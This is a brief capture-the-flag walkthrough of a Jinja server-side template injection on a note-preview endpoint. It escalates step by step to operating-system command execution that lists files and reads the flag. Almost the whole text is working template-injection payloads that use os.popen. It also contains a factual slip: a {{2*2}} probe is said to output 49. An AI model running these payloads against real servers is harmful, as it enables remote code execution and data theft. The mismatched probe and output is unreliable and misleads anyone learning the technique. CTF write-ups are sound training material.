- Step 1:-

Players explore the site.

Endpoints discovered:

```
/
 /create
 /preview
```

The one we look into is:

`/preview?note=`

- Step 2:-

Try:

`/preview?note={{2*2}}`

Output:

`49`

SSTI confirmed.

- Step 3:-

Classic Jinja payload:

`{{''.__class__.__mro__[1].__subclasses__()}}`

This reveals all Python classes.

Then:

`/preview?note={{config.__class__.__init__.__globals__['os'].popen('ls').read()}}`

Then read the flag:

`/preview?note={{config.__class__.__init__.__globals__['os'].popen('cat flag.txt').read()}}`
